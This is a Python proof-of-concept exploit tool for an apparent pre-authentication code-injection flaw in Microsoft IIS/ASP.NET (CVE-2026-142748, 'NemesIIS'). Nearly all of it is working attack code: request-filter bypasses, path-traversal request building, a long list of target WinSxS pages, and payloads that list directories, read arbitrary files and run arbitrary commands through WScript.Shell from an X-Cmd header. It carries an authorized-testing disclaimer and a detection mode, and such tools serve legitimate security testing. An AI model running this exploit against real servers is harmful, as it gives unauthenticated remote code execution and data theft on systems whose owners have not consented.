#!/usr/bin/env python3
"""
nemesiis_tool.py - CVE-2026-142748 (NemesIIS) proof-of-concept.

Pre-authentication code injection in Microsoft IIS / ASP.NET Framework. A
cookieless "(X(A))" segment plus legacy path normalization reaches a stock VB
default.aspx under \\Windows\\WinSxS\\...aspnet_webadmin...; the request path is
written unescaped into that page's #ExternalSource line pragma, so we close the
pragma and inject VB that runs in the page type's static constructor
(Shared Sub New) before the path error is raised.

Because the whole payload is one URL path segment, it is bounded by the IIS
UrlSegmentMaxLength limit (default 260 bytes); the actions below all use short,
in-process .NET calls to stay under it.

FOR AUTHORIZED SECURITY TESTING ONLY. Each action executes code on the target,
and exploitation attempts can crash the IIS worker (availability impact).

Usage:
    python3 nemesiis_tool.py https://target --detect          # confirm exposure
    python3 nemesiis_tool.py https://target --whoami           # prove code execution
    python3 nemesiis_tool.py https://target --cwd              # worker's current directory
    python3 nemesiis_tool.py https://target --path c:/inetpub/wwwroot
    python3 nemesiis_tool.py https://target --read c:/windows/win.ini
    python3 nemesiis_tool.py https://target --cmd "ipconfig /all"  # command via X-Cmd header
    python3 nemesiis_tool.py https://target --probe            # measure segment limit
    python3 nemesiis_tool.py https://target --proxy http://127.0.0.1:8080 -v
"""

import argparse
import socket
import ssl
import sys
from urllib.parse import urlsplit

# Filter bypasses required to keep the injected VB valid:
#   * ASCII double-quotes are banned, so string literals use curly quotes.
#   * newlines are U+2028 (line separator), not CR/LF.
LS = "\u2028"   # line separator   -> %E2%80%A8
OQ = "\u201c"   # left curly quote  -> %E2%80%9C  (opens a VB string literal)
CQ = "\u201d"   # right curly quote -> %E2%80%9D  (closes it)

MARKER_HEADER = "X-Marker"
CMD_HEADER = "X-Cmd"


def vb_string(text):
    """Return a VB string literal delimited by curly quotes."""
    return OQ + text + CQ


def wrap(body):
    """
    Wrap payload statements in the scaffolding that closes the #ExternalSource
    pragma, opens a static constructor, and comments out the rest of the URL.
    Statements are joined with U+2028 line separators.
    """
    return LS.join(
        [":" + CQ + ",1)", "#If P=0", "End Sub", "Shared Sub New"]
        + body
        + ["r.End", "End Sub", "Sub R(__ctrl)", "#Const P=1", "#EndIf", "'"]
    )


def _preamble(marker):
    """The two statements every payload starts with: grab Response, set marker."""
    return [
        "Dim r=HttpContext.Current.Response",
        "r.AppendHeader(" + vb_string(MARKER_HEADER) + "," + vb_string(marker) + ")",
    ]


def build_code_detect(marker):
    """Detection only: set the marker header and nothing else (shortest payload)."""
    return wrap(_preamble(marker))


def build_code_echo(text, marker):
    """Write an arbitrary string to the response body (proves response control)."""
    return wrap(_preamble(marker) + ["r.Write(" + vb_string(text) + ")"])


def build_code_whoami(marker):
    """Write the worker's identity, e.g. the app-pool account (RCE proof)."""
    return wrap(_preamble(marker) + [
        "r.Write(System.Security.Principal.WindowsIdentity.GetCurrent().Name)",
    ])


def build_code_cwd(marker):
    """Write the worker's current directory (filesystem-independent RCE proof)."""
    return wrap(_preamble(marker) + ["r.Write(System.IO.Directory.GetCurrentDirectory())"])


def build_code(path, marker):
    """List a directory via System.IO.Directory, entries joined by '|'."""
    # System.IO is fully qualified: it is not in the default ASP.NET page
    # <namespaces>, so a bare "IO.Directory" would fail to compile.
    return wrap(_preamble(marker) + [
        "r.Write(String.Join(" + vb_string("|")
        + ",System.IO.Directory.GetFileSystemEntries(" + vb_string(path) + ")))",
    ])


def build_code_cmd():
    """
    Run a command taken at runtime from the X-Cmd request header and write its
    stdout to the response body.

    The command travels in a header, not the URL path, so it is not bounded by
    UrlSegmentMaxLength and may be any length; only this fixed loader occupies the
    segment. CreateObject("WScript.Shell").Exec is used instead of
    ProcessStartInfo because the type name is short enough to fit the budget.

    This payload sets no marker header - there is no room for one - so a hit is a
    200 response with a non-empty body rather than a returned marker.
    """
    return wrap([
        "Dim r=HttpContext.Current.Response",
        "Dim o=CreateObject(" + vb_string("WScript.Shell")
        + ").Exec(HttpContext.Current.Request.Headers(" + vb_string(CMD_HEADER) + "))",
        "r.Write(o.StdOut.ReadAll())",
    ])


def build_code_read(path, marker):
    """Read a file via System.IO.File.ReadAllText and write its contents."""
    # Relative paths resolve against the worker's cwd (usually
    # C:\\Windows\\System32\\inetsrv), so prefer an absolute path.
    return wrap(_preamble(marker) + [
        "r.Write(System.IO.File.ReadAllText(" + vb_string(path) + "))",
    ])


def encode_path(raw_path):
    """
    Percent-encode only the sequences nuclei encodes (space, '#', U+2028, the two
    curly quotes) and leave everything else literal. Standard urllib quoting must
    not be used: '/', '\\', '.', '(', ')', ',', "'" and '?' must reach the server
    verbatim. '#' is encoded because a literal '#' is the URL fragment delimiter
    and would truncate the request.
    """
    return (raw_path
            .replace(" ", "%20")
            .replace("#", "%23")
            .replace(LS, "%E2%80%A8")
            .replace(OQ, "%E2%80%9C")
            .replace(CQ, "%E2%80%9D"))


def build_request_path(winsxs_target, code):
    """
    Assemble the full request target for one WinSxS component path. The target
    already includes the page name (e.g. '<dir>/default.aspx'), so the page is
    not appended here: different builds and components use different stock pages
    (default.aspx, error.aspx, WebFeed.aspx, ...).
    """
    # Path-traversal climb back out of the fake "sss.../" segment to the real
    # page: "..?\" + 13x "..\" + "..?x"  (14 backslashes). The exact count must
    # match the live template; building it avoids miscounting literal escapes.
    traversal = "/..?\\" + "..\\" * 13 + "..?x"
    tail = ("/.../.../.../.../.../.../.../.../Windows/WinSxS/"
            + winsxs_target
            + "/"
            + "s" * 42
            + traversal)
    return encode_path("/(X(A))/" + code + tail)


# WinSxS component paths holding a stock VB ASP.NET page, per architecture and
# .NET Framework / OS build. The target must have the matching build installed,
# so the tool tries each until one responds. Each entry includes its page name,
# which is usually default.aspx but is error.aspx on some recent builds and
# WebFeed.aspx / Default.aspx on the RD Web (tsportal) components.
# Source: nuclei-templates PR #18368 and PR #18372.
WINSXS_DIRS = [
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_ef6ed2fb18694515/default.aspx",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15713.0_none_ed855a5f1b45acc8/default.aspx",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_e62aa92153a1f37b/default.aspx",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15912.0_none_f151494915932ca3/default.aspx",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14305.0_none_fcbb17e70d035e22/default.aspx",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_ef68d661186ea5c4/default.aspx",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15744.161_none_e43af07bbe6f8f08/default.aspx",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15744.551_none_e43af837be6f8353/default.aspx",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15552.17062_none_5c076eac410995cb/default.aspx",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14928.17072_none_54c0ce049c17eb90/default.aspx",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14320.17035_none_b49003d23d027f4f/default.aspx",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.10608.17020_none_6659cc18553657c6/default.aspx",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9696.16561_none_22a60268a7161780/default.aspx",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9680.16462_none_2197a952a8096c9d/default.aspx",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9664.16426_none_1d363a66af05244f/default.aspx",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9648.17035_none_18da414ab5fbd672/default.aspx",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9632.17020_none_17cb7076b6ef78c3/default.aspx",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9296.16561_none_01eacd562be8b2fc/default.aspx",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9280.16462_none_00dc74402cdc0819/default.aspx",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9264.16426_none_fc7b055433d7bfcb/default.aspx",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9248.17035_none_f81f0c383ace71ee/default.aspx",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9232.17020_none_f7103b643bc2143f/default.aspx",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.10608.17020_none_1eac954140ba2ec0/default.aspx",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14305.0_none_b50de10ff887351c/default.aspx",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14320.17035_none_6ce2ccfb28865649/default.aspx",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14928.17072_none_0d13972d879bc28a/default.aspx",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15552.17062_none_145a37d52c8d6cc5/default.aspx",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15713.0_none_a5d8238806c983c2/default.aspx",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15744.161_none_9c8db9a4a9f36602/default.aspx",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_a7c19c2403ed1c0f/default.aspx",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_a7bb9f8a03f27cbe/default.aspx",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15912.0_none_a9a412720117039d/default.aspx",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_9e7d724a3f25ca75/default.aspx",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15928.5_none_a9aa1d8801118dbb/default.aspx",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9232.17020_none_af63048d2745eb39/default.aspx",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9248.17035_none_b071d561265248e8/default.aspx",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9264.16426_none_b4cdce7d1f5b96c5/default.aspx",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9280.16462_none_b92f3d69185fdf13/default.aspx",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9296.16561_none_ba3d967f176c89f6/default.aspx",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9632.17020_none_d01e399fa2734fbd/default.aspx",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9648.17035_none_d12d0a73a17fad6c/default.aspx",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9664.16426_none_d589038f9a88fb49/default.aspx",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9680.16462_none_d9ea727b938d4397/default.aspx",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9696.16561_none_daf8cb919299ee7a/default.aspx",
    "arm64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_a7bb9ee803f27e02/default.aspx",
    "arm64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15912.0_none_a9a411d0011704e1/default.aspx",
    "arm64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_9e7d71a83f25cbb9/default.aspx",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15928.5_none_f157545f158db6c1/default.aspx",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15805.0_none_a7c09bda03ee02b8/default.aspx",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15805.0_none_ef6dd2b1186a2bbe/default.aspx",
    "x86_netfx-aspnet_webadmin_b03f5f7f11d50a3a_10.0.19041.1_none_a0c3511bd585129a/default.aspx",
    "amd64_netfx-aspnet_webadmin_b03f5f7f11d50a3a_10.0.19041.1_none_59161a44c108e994/default.aspx",
    "x86_netfx-aspnet_webadmin_b03f5f7f11d50a3a_10.0.14393.0_none_96dbb48be4b4810e/default.aspx",
    "amd64_netfx-aspnet_webadmin_b03f5f7f11d50a3a_10.0.14393.0_none_4f2e7db4d0385808/default.aspx",
    "x86_netfx-aspnet_webadmin_b03f5f7f11d50a3a_6.3.9600.16384_none_fae7ec4908907629/default.aspx",
    "x86_netfx-aspnet_webadmin_b03f5f7f11d50a3a_6.1.7600.16385_none_b462020700d120ce/default.aspx",
    "amd64_netfx-aspnet_webadmin_b03f5f7f11d50a3a_6.1.7600.16385_none_6cb4cb2fec54f7c8/default.aspx",
    "x86_netfx-aspnet_webadmin_b03f5f7f11d50a3a_10.0.10240.16384_none_ade2670fb998a779/default.aspx",
    "amd64_netfx-aspnet_webadmin_b03f5f7f11d50a3a_10.0.26100.1_none_3c6d2502e391e75a/error.aspx",
    "x86_netfx-aspnet_webadmin_b03f5f7f11d50a3a_10.0.26100.1_none_841a5bd9f80e1060/error.aspx",
    "amd64_netfx-aspnet_webadmin_b03f5f7f11d50a3a_6.3.9600.16384_none_b33ab571f4144d23/error.aspx",
    "amd64_tsportalwebfeed_31bf3856ad364e35_10.0.20348.5866_none_df1da25020777741/WebFeed.aspx",
    "amd64_tsportalwebfeed_31bf3856ad364e35_10.0.20348.2849_none_df1b57b220799a01/WebFeed.aspx",
    "amd64_tsportalwebpart_31bf3856ad364e35_10.0.20348.1_none_be04efa9b8a1c1d2/Default.aspx",
    "amd64_tsportalwebpart_31bf3856ad364e35_10.0.14393.4169_none_aa5808974a2aac6c/Default.aspx",
    "amd64_tsportalwebfeed_31bf3856ad364e35_10.0.14393.4046_none_aca4a72b48a4220f/WebFeed.aspx",
    "amd64_tsportalwebfeed_31bf3856ad364e35_10.0.14393.0_none_644de88504cde0e5/WebFeed.aspx",
    "amd64_tsportalwebpart_31bf3856ad364e35_10.0.14393.0_none_620a5da1064dcfc0/Default.aspx",
    "amd64_tsportalwebpart_31bf3856ad364e35_6.3.9600.16384_none_25545230c39231cd/Default.aspx",
    "amd64_tsportalwebpart_31bf3856ad364e35_6.3.9600.19599_none_254e432ac39613a2/Default.aspx",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9600.16384_none_cab888d3aa59446e/default.aspx",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9600.16384_none_1265bfaabed56d74/default.aspx",
    "amd64_netfx-aspnet_webadmin_b03f5f7f11d50a3a_10.0.16299.15_none_b34124018d48249d/default.aspx",
    "x86_netfx-aspnet_webadmin_b03f5f7f11d50a3a_10.0.16299.15_none_faee5ad8a1c44da3/default.aspx",
    "amd64_netfx-aspnet_webadmin_b03f5f7f11d50a3a_10.0.22000.1_none_34f74f76eea7a107/default.aspx",
    "x86_netfx-aspnet_webadmin_b03f5f7f11d50a3a_10.0.22000.1_none_7ca4864e0323ca0d/default.aspx",
    "amd64_netfx-aspnet_webadmin_b03f5f7f11d50a3a_10.0.22621.1_none_3421041af08c64f0/default.aspx",
    "x86_netfx-aspnet_webadmin_b03f5f7f11d50a3a_10.0.22621.1_none_7bce3af205088df6/default.aspx",
    "amd64_netfx-aspnet_webadmin_b03f5f7f11d50a3a_10.0.17763.1_none_544ec010c8f241db/default.aspx",
    "x86_netfx-aspnet_webadmin_b03f5f7f11d50a3a_10.0.17763.1_none_9bfbf6e7dd6e6ae1/default.aspx",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9200.16384_none_a9fd53c12f2bdfea/default.aspx",
    "x86_netfx-aspnet_webadmin_b03f5f7f11d50a3a_10.0.18362.1_none_9e72a8b9d9504e1d/default.aspx",
    "amd64_netfx-aspnet_webadmin_b03f5f7f11d50a3a_10.0.10240.16384_none_66353038a51c7e73/default.aspx",
    "amd64_netfx-aspnet_webadmin_b03f5f7f11d50a3a_10.0.10586.0_none_474b48f2dc42810e/default.aspx",
    "x86_netfx-aspnet_webadmin_b03f5f7f11d50a3a_10.0.10586.0_none_8ef87fc9f0beaa14/default.aspx",
    "amd64_netfx-aspnet_webadmin_b03f5f7f11d50a3a_10.0.15063.0_none_517e0f04cc6e1ccf/default.aspx",
    "x86_netfx-aspnet_webadmin_b03f5f7f11d50a3a_10.0.15063.0_none_992b45dbe0ea45d5/default.aspx",
    "amd64_netfx-aspnet_webadmin_b03f5f7f11d50a3a_10.0.17134.1_none_5523dd92c70e97dd/default.aspx",
    "x86_netfx-aspnet_webadmin_b03f5f7f11d50a3a_10.0.17134.1_none_9cd11469db8ac0e3/default.aspx",
    "amd64_netfx-aspnet_webadmin_b03f5f7f11d50a3a_10.0.18362.1_none_56c571e2c4d42517/default.aspx",
    "x86_netfx-aspnet_webadmin_b03f5f7f11d50a3a_6.2.9200.16384_none_eadb4851f45d37fe/default.aspx",
    "amd64_netfx-aspnet_webadmin_b03f5f7f11d50a3a_6.2.9200.16384_none_a32e117adfe10ef8/default.aspx",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15671.0_none_a3efaa8209a50661/default.aspx",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15671.0_none_eb9ce1591e212f67/default.aspx",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15522.0_none_a20a33e60c7dd18a/default.aspx",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15522.0_none_e9b76abd20f9fa90/default.aspx",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.10586.0_none_14123c4d8c35afb1/default.aspx",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.10586.0_none_5bbf7324a0b1d8b7/default.aspx",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9200.16384_none_f1aa8a9843a808f0/default.aspx",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.10240.16384_none_5c90a48014f30eae/default.aspx",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.10240.16384_none_a43ddb57296f37b4/default.aspx",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14917.0_none_c076af1be76b33b1/default.aspx",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14917.0_none_0823e5f2fbe75cb7/default.aspx",
]


def component(winsxs_target):
    """Short label for a target, e.g. 'amd64 4.0.15806.0' or 'x86 10.0.26100.1 (error.aspx)'."""
    dir_part, _, page = winsxs_target.partition("/")
    tokens = dir_part.split("_")
    arch = tokens[0]
    version = next((t for t in tokens if t[:1].isdigit() and "." in t), "?")
    label = f"{arch} {version}"
    if page and page.lower() != "default.aspx":
        label += f" ({page})"
    return label


def open_socket(scheme, host, port, timeout, insecure, proxy):
    """Connect to (host, port), tunnelling through an HTTP proxy via CONNECT."""
    if proxy:
        pu = urlsplit(proxy)
        if pu.scheme not in ("http", ""):
            raise ValueError("only http:// proxies are supported")
        sock = socket.create_connection((pu.hostname, pu.port or 8080), timeout=timeout)
        sock.sendall((f"CONNECT {host}:{port} HTTP/1.1\r\n"
                      f"Host: {host}:{port}\r\n\r\n").encode("ascii"))
        resp = b""
        while b"\r\n\r\n" not in resp:
            chunk = sock.recv(4096)
            if not chunk:
                break
            resp += chunk
        status_line = resp.split(b"\r\n", 1)[0].decode("latin-1", "replace")
        if " 200 " not in status_line:
            sock.close()
            raise ConnectionError(f"proxy CONNECT failed: {status_line!r}")
    else:
        sock = socket.create_connection((host, port), timeout=timeout)

    if scheme == "https":
        ctx = ssl.create_default_context()
        if insecure:
            ctx.check_hostname = False
            ctx.verify_mode = ssl.CERT_NONE
        sock = ctx.wrap_socket(sock, server_hostname=host)
    return sock


def send_raw(scheme, host, port, path, timeout, insecure, proxy=None, extra_headers=None):
    """
    Send one raw GET and return (status, headers, body).

    Raw sockets are used, not requests/urllib, because those libraries normalize
    the URL (collapsing dot-segments and re-encoding characters) and would
    destroy the hand-crafted request path the exploit depends on.
    """
    lines = [f"GET {path} HTTP/1.1", f"Host: {host}"]
    lines += list(extra_headers or [])
    lines += ["Connection: close", "", ""]
    request = "\r\n".join(lines).encode("utf-8")
    sock = open_socket(scheme, host, port, timeout, insecure, proxy)
    try:
        sock.sendall(request)
        chunks = []
        while True:
            data = sock.recv(65536)
            if not data:
                break
            chunks.append(data)
    finally:
        sock.close()

    raw = b"".join(chunks)
    head, _, body = raw.partition(b"\r\n\r\n")
    status_line, *header_lines = head.decode("latin-1").split("\r\n")
    try:
        status = int(status_line.split(" ", 2)[1])
    except (IndexError, ValueError):
        status = -1
    headers = {}
    for line in header_lines:
        if ":" in line:
            k, v = line.split(":", 1)
            headers[k.strip().lower()] = v.strip()
    return status, headers, body.decode("utf-8", "replace")


def is_hit(status, headers, marker):
    """A hit is a 200 that carries our marker header back."""
    return status == 200 and headers.get("x-marker") == marker


def probe_limit(scheme, host, port, args, insecure):
    """
    Binary-search the largest code segment the host accepts. Padded echo payloads
    are used because they cannot fail at compile or runtime, so a miss means the
    request was rejected for length.
    """
    base = len(build_code_echo("", args.marker))

    def hits(dir_, target_len):
        code = build_code_echo("A" * max(0, target_len - base), args.marker)
        req = build_request_path(dir_, code)
        try:
            st, hd, _ = send_raw(scheme, host, port, req, args.timeout, insecure, args.proxy)
        except Exception as exc:
            print(f"[!] probe at {len(code)}: {exc}")
            return False, None
        return is_hit(st, hd, args.marker), st

    dirs = [args.dir] if args.dir else WINSXS_DIRS
    workdir = next((d for d in dirs if hits(d, base)[0]), None)
    if workdir is None:
        print("No directory answered the minimal echo payload: host not vulnerable "
              "here, or no listed WinSxS version matches.")
        return 1
    print(f"[*] probing on component {component(workdir)}; minimal segment {base} accepted.")

    lo, hi, best = base, 400, base
    while lo <= hi:
        mid = (lo + hi) // 2
        ok, st = hits(workdir, mid)
        print(f"    segment {mid}: {'accepted' if ok else f'rejected (status {st})'}")
        if ok:
            best, lo = mid, mid + 1
        else:
            hi = mid - 1

    print(f"\n[=] largest accepted code segment on {host}: {best} chars")
    print(f"    whoami needs {len(build_code_whoami(args.marker))}, "
          f"listing c:/ needs {len(build_code('c:/', args.marker))}.")
    print(f"    Re-run with  --max-segment {best}  to size payloads to this host.")
    return 0


def select_payload(args):
    """Translate the chosen action flag into (code, description)."""
    def no_quotes(value, flag):
        if any(q in value for q in ('"', OQ, CQ)):
            sys.exit(f"[!] {flag} must not contain quotes (the payload has no escaping)")

    if args.detect:
        return build_code_detect(args.marker), "detection (marker header only)"
    if args.echo is not None:
        no_quotes(args.echo, "--echo")
        return build_code_echo(args.echo, args.marker), f"echo {args.echo!r}"
    if args.read is not None:
        no_quotes(args.read, "--read")
        return build_code_read(args.read, args.marker), f"read {args.read}"
    if args.cmd is not None:
        if "\r" in args.cmd or "\n" in args.cmd:
            sys.exit("[!] --cmd must not contain newlines (it is sent as an HTTP header)")
        return build_code_cmd(), f"cmd /c {args.cmd}"
    if args.whoami:
        return build_code_whoami(args.marker), "worker identity"
    if args.cwd:
        return build_code_cwd(args.marker), "current working directory"
    return build_code(args.path, args.marker), f"listing of {args.path}"


def report_hit(args, host, ver, full, what, body):
    """Print the result of a successful hit according to the chosen action."""
    if args.detect:
        print(f"\n[+] VULNERABLE: {host} is exploitable via component {ver}.\n"
              f"    An unauthenticated request executed injected .NET code\n"
              f"    (the {MARKER_HEADER} header was returned). No data was read.\n"
              f"\n    Component directory (pass to --dir for follow-up actions):\n"
              f"    {full}")
        return

    print(f"\n=== {what} on {host} (component {ver}) ===\n")
    out = body.strip()
    if (args.whoami or args.cwd or args.cmd is not None
            or args.echo is not None or args.read is not None):
        print(out or "(empty body - the action threw or returned nothing)")
    elif out:
        print("\n".join(out.split("|")))
    else:
        print("(empty body - the code ran and returned 200 with the marker, but the\n"
              " listing was empty: either an empty directory, or the app-pool identity\n"
              " cannot read this path. Try a --path the application can read.)")


MISS_HELP = """
No directory produced a hit. Likely causes (run with -v to tell them apart):
  404.14          code segment too long for this host's UrlSegmentMaxLength
  500             VB compile/runtime error in the injected code
  400 / 404.11    request filtering (double-escaping, the '..' sequences)
  200, no marker  header stripped by a proxy/WAF in front of the site
  reset/timeout   WAF dropped the request
Otherwise: patched, a WinSxS version not in the list, or hosted off the Windows drive.
""".rstrip()


def parse_args():
    ap = argparse.ArgumentParser(description="CVE-2026-142748 (NemesIIS) proof-of-concept")
    ap.add_argument("target", help="base URL, e.g. https://host:443")
    ap.add_argument("--path", default="c:/", help="directory to list (default: c:/)")
    ap.add_argument("--detect", action="store_true",
                    help="detection only: shortest marker-header payload, no data read")
    ap.add_argument("--whoami", action="store_true",
                    help="return the worker's identity, e.g. the app-pool account")
    ap.add_argument("--cwd", action="store_true",
                    help="return the worker's current working directory")
    ap.add_argument("--echo", metavar="TEXT",
                    help="write TEXT to the response body (no quotes)")
    ap.add_argument("--read", metavar="FILE",
                    help="read a file (use '/' not '\\\\'; prefer an absolute path)")
    ap.add_argument("--cmd", metavar="COMMAND",
                    help="run 'cmd.exe /c COMMAND' via WScript.Shell; COMMAND is sent in "
                         "the X-Cmd header (any length). Detects on a 200 with a body, "
                         "not the marker.")
    ap.add_argument("--probe", action="store_true",
                    help="measure the host's largest accepted code segment")
    ap.add_argument("--marker", default="NEMESIISpoc1", help="marker header value")
    ap.add_argument("--max-segment", type=int, default=260,
                    help="refuse a code segment longer than this (IIS default 260)")
    ap.add_argument("--dir", help="try only this one WinSxS directory")
    ap.add_argument("--proxy", help="HTTP proxy, e.g. http://127.0.0.1:8080")
    ap.add_argument("--insecure", action="store_true", help="skip TLS verification")
    ap.add_argument("--timeout", type=float, default=10.0, help="socket timeout (seconds)")
    ap.add_argument("-v", "--verbose", action="store_true",
                    help="print status and a body snippet for every attempt")
    return ap.parse_args()


def main():
    args = parse_args()

    u = urlsplit(args.target)
    scheme = u.scheme or "http"
    host = u.hostname
    if not host:
        sys.exit("could not parse a host from the target URL")
    port = u.port or (443 if scheme == "https" else 80)
    insecure = args.insecure or bool(args.proxy)

    if args.probe:
        return probe_limit(scheme, host, port, args, insecure)

    code, what = select_payload(args)
    seg = len(code)
    if seg > args.max_segment:
        sys.exit(f"[!] injected code is {seg} chars, over the {args.max_segment}-byte "
                 f"URL-segment limit by {seg - args.max_segment}. IIS would reject it "
                 f"with 404.14 before the code runs. Use a shorter action.")
    if args.verbose:
        print(f"[*] code segment: {seg}/{args.max_segment} chars  ({what})")

    # --cmd carries the command in the X-Cmd header and sets no marker, so it is
    # detected by a 200 with a non-empty body rather than the returned marker.
    extra_headers = [f"{CMD_HEADER}: cmd /c {args.cmd}"] if args.cmd is not None else None

    for d in [args.dir] if args.dir else WINSXS_DIRS:
        ver = component(d)
        try:
            status, headers, body = send_raw(scheme, host, port,
                                             build_request_path(d, code),
                                             args.timeout, insecure, args.proxy,
                                             extra_headers)
        except Exception as exc:
            print(f"[!] {ver}: {exc}")
            continue

        if args.cmd is not None:
            hit = status == 200 and bool(body.strip())
            marker_note = "body" if hit else headers.get("x-marker")
        else:
            hit = is_hit(status, headers, args.marker)
            marker_note = headers.get("x-marker")
        print(f"{'[+] HIT ' if hit else '[-]     '}{ver}: "
              f"status={status} x-marker={marker_note!r}")
        if args.verbose:
            print(f"        body[:300]: {body.strip().replace(chr(10), ' ')[:300]!r}")

        if hit:
            report_hit(args, host, ver, d, what, body)
            return 0

    print(MISS_HELP)
    return 1


if __name__ == "__main__":
    sys.exit(main())
